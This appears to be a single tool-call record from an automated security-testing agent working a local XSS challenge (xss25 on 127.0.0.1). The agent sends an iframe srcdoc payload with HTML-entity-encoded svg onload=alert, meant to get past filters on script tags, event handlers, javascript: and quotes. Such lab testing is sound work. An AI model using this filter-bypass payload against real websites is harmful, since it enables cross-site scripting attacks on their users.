# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试iframe srcdoc+HTML实体编码绕过script/on*/javascript/引号过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, verify iframe srcdoc with HTML entity encoded javascript:alert(XSS)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"POST","post-params":"solution=\u003ciframe srcdoc=\u0026lt;svg onload=alert\u0026amp;lpar;XSS\u0026amp;rpar;\u0026gt;","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"human_readable_thought":"测试iframe srcdoc+HTML实体编码绕过script/on*/javascript/引号过滤","identifier":"xss_iframe_srcdoc_no_script","next_movements":[{"id":"xss_bypass_attempt","op":"doing"}]}
```

